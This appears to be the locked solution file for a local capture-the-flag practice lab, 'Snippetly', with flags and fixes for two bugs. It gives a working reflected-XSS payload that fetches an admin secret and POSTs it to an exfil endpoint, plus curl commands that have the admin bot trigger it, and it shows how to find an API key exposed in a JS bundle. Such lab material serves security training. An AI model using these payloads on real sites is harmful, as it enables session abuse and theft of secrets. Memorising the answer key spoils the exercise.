# Snippetly — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution snippetly`.

Start with `bountylab start snippetly` and open `http://127.0.0.1:18096`.

---

## 1. `reflected-xss-search` (high, CWE-79, 450 points)

**Root cause:** `/search?q=` is inserted into `<h2>Results for: ${q}</h2>`
without escaping, and the admin bot opens reported URLs with its cookie.

1. Build the payload (URL-encoded):

```
<script>fetch('/api/admin/secret').then(r=>r.text()).then(t=>fetch('/api/exfil',{method:'POST',body:t}))</script>
```

```powershell
$payload = [uri]::EscapeDataString("<script>fetch('/api/admin/secret').then(r=>r.text()).then(t=>fetch('/api/exfil',{method:'POST',body:t}))</script>")
$url = "http://127.0.0.1:18096/search?q=$payload"
```

2. Report it to the admin bot:

```powershell
@{ url = $url } | ConvertTo-Json -Compress | Set-Content -Encoding ascii r.json
curl.exe -s -X POST http://127.0.0.1:18096/api/report -H "Content-Type: application/json" --data-binary "@r.json"
```

3. Read what the admin's browser sent to the exfil endpoint:

```powershell
curl.exe -s http://127.0.0.1:18096/api/exfil
```

```
FLAG{r3fl3ct3d_xss_1n_th3_s34rch}
```

**Fix:** escape output (`htmlspecialchars`-style), use textContent, and set a
strict CSP.

---

## 2. `secret-in-js-bundle` (medium, CWE-540, 300 points)

**Root cause:** `public/app.js` ships `ADMIN_API_KEY` (and exposes it as
`window.adminKey`).

```powershell
curl.exe -s http://127.0.0.1:18096/static/app.js | Select-String "ADMIN_API_KEY"
```

```
FLAG(s3cr3ts_1n_th3_js_bundl3)
```

**Fix:** never put secrets in client code; move privileged calls server-side.

---

## Flags

Submit with `bountylab submit snippetly <flag>`.
